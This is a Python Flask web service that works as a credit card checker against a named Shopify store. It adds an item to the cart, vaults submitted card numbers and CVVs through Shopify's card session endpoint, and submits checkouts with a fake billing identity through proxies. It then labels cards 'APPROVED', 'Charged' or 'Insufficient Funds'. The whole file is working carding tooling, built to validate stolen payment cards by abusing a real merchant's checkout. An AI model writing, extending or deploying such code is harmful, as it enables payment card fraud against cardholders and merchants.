from flask import Flask, request, jsonify
import asyncio, httpx, re, uuid, os

app = Flask(__name__)

VARIANT_ID = 51064745918650
GQL = "https://www.doyoueven.com/checkouts/unstable/graphql"
VAULT_URL = "https://elb.deposit.shopifycs.com/sessions"
PORT = int(os.environ.get("PORT", 10000))

BASE_HEADERS = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/124.0.0.0",
    "Content-Type": "application/json",
    "X-Shopify-Checkout-Version": "2025-03-18",
}

MUTATION = """
mutation Submit($input: NegotiationInput!, $attemptToken: String!) {
  submitForCompletion(input: $input, attemptToken: $attemptToken) {
    __typename
    ... on SubmitSuccess { receipt { __typename } renderContextToken }
    ... on SubmittedForCompletion { receipt { __typename } }
    ... on SubmitAlreadyAccepted { receipt { __typename } }
    ... on SubmitFailed { reason }
    ... on SubmitRejected { __typename }
    ... on CheckpointDenied { __typename }
    ... on Throttled { __typename }
    ... on TooManyAttempts { __typename }
    ... on TooManyRequests { __typename }
  }
}
"""

def luhn(n):
    total = 0
    for i, d in enumerate(str(n)[::-1]):
        x = int(d)
        if i % 2 == 1:
            x *= 2
            if x > 9: x -= 9
        total += x
    return total % 10 == 0

def parse_proxy(proxy_str):
    if not proxy_str:
        return None
    p = proxy_str.strip()
    parts = p.split(":")
    if len(parts) == 4:
        host, port, user, pwd = parts
        return f"http://{user}:{pwd}@{host}:{port}"
    if len(parts) == 2:
        return f"http://{p}"
    return None

def classify(resp_type, reason=None):
    t = str(resp_type)
    r = str(reason or "")
    if t in ("SubmitSuccess", "SubmittedForCompletion", "SubmitAlreadyAccepted"):
        return "APPROVED", "Charged"
    if t == "CheckpointDenied":
        return "APPROVED", "3DS Required"
    if t == "Throttled":
        return "ERROR", "Throttled"
    if t in ("TooManyAttempts", "TooManyRequests"):
        return "ERROR", "Rate Limited"
    if t == "SubmitFailed":
        r_up = r.upper()
        if any(x in r_up for x in ["INSUFFICIENT", "FUNDS"]):
            return "APPROVED", "Insufficient Funds"
        if any(x in r_up for x in ["CVV", "CVC", "SECURITY"]):
            return "DECLINED", "Invalid CVV"
        if any(x in r_up for x in ["EXPIRED"]):
            return "DECLINED", "Expired Card"
        if any(x in r_up for x in ["3D", "AUTH"]):
            return "APPROVED", "3DS Required"
        return "DECLINED", r or "Declined"
    if t == "SubmitRejected":
        return "DECLINED", "Rejected"
    return "ERROR", t

def build_billing():
    # Correct BillingAddressInput shape from schema introspection
    return {
        "streetAddress": {
            "firstName": "John",
            "lastName": "Doe",
            "address1": "123 Main St",
            "city": "Sydney",
            "countryCode": "AU",
            "zoneCode": "NSW",
            "postalCode": "2000",
            "phone": "+61400000000"
        },
        "postalCode": {
            "countryCode": "AU",
            "zoneCode": "NSW",
            "postalCode": "2000"
        }
    }

def build_money(amount="0.00", currency="AUD"):
    # Correct MoneyConstraintInput shape: value -> MoneyInput { amount, currencyCode }
    return {
        "value": {
            "amount": amount,
            "currencyCode": currency
        }
    }

async def check_card(cc, proxy_str=None):
    parts = cc.strip().split("|")
    if len(parts) != 4:
        return {"status": "ERROR", "message": "Invalid format. Use: number|mm|yyyy|cvv"}

    number, mm, yy, cvv = parts
    number = re.sub(r"\D", "", number)
    yy = yy if len(yy) == 4 else "20" + yy

    if not luhn(number):
        return {"status": "DECLINED", "message": "Luhn check failed"}

    proxy_url = parse_proxy(proxy_str)
    transport = httpx.AsyncHTTPTransport(proxy=proxy_url) if proxy_url else None

    try:
        async with httpx.AsyncClient(
            verify=False,
            follow_redirects=True,
            timeout=45,
            transport=transport
        ) as c:
            # 1 - cart
            await c.post("https://www.doyoueven.com/cart/add.js",
                json={"items": [{"id": VARIANT_ID, "quantity": 1}]},
                headers=BASE_HEADERS)
            await asyncio.sleep(1.5)

            # 2 - checkout token
            r = await c.get("https://www.doyoueven.com/checkout", follow_redirects=True)
            m = re.search(r"/checkouts/cn/([A-Za-z0-9_-]{10,})/", str(r.url))
            if not m:
                return {"status": "ERROR", "message": "No checkout token"}
            token = m.group(1)

            # 3 - vault card
            rv = await c.post(VAULT_URL,
                json={"credit_card": {
                    "number": number, "month": int(mm),
                    "year": int(yy[-2:]), "verification_value": cvv,
                    "name": "John Doe"
                }},
                headers={"Origin": "https://checkout.shopify.com", "Content-Type": "application/json"})
            sid = rv.json().get("id")
            if not sid:
                return {"status": "ERROR", "message": "Card vault failed"}

            # 4 - session token from cookie
            essential = c.cookies.get("_shopify_essential", "")

            billing = build_billing()
            money = build_money()

            variables = {
                "attemptToken": str(uuid.uuid4()),
                "input": {
                    "sessionInput": {"sessionToken": essential},
                    "payment": {
                        "totalAmount": money,
                        "allowStoreCredit": False,
                        "billingAddress": billing,
                        "paymentLines": [{
                            "amount": money,
                            "paymentMethod": {
                                "directPaymentMethod": {
                                    "sessionId": sid,
                                    "billingAddress": billing
                                }
                            }
                        }]
                    }
                }
            }

            rp = await c.post(GQL,
                json={"query": MUTATION, "variables": variables},
                headers=BASE_HEADERS)

            data = rp.json()
            errors = data.get("errors")
            if errors:
                return {"status": "ERROR", "message": errors[0].get("message", "GQL error")}

            result = data.get("data", {}).get("submitForCompletion", {})
            typename = result.get("__typename", "Unknown")
            reason = result.get("reason", "")
            status, message = classify(typename, reason)

            return {
                "status": status,
                "message": message,
                "typename": typename,
                "card": cc,
                "token": token
            }

    except httpx.TimeoutException:
        return {"status": "ERROR", "message": "Timeout"}
    except Exception as e:
        return {"status": "ERROR", "message": str(e)[:200]}

@app.route("/shopify")
def shopify():
    cc = request.args.get("cc", "").strip()
    proxy = request.args.get("proxy", "").strip()
    if not cc:
        return jsonify({"status": "ERROR", "message": "cc param required. Format: number|mm|yyyy|cvv"}), 400
    loop = asyncio.new_event_loop()
    try:
        result = loop.run_until_complete(check_card(cc, proxy or None))
    finally:
        loop.close()
    return jsonify(result)

@app.route("/")
def index():
    return jsonify({"status": "ok", "usage": "/shopify?cc=number|mm|yyyy|cvv&proxy=host:port:user:pass"})

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=PORT)
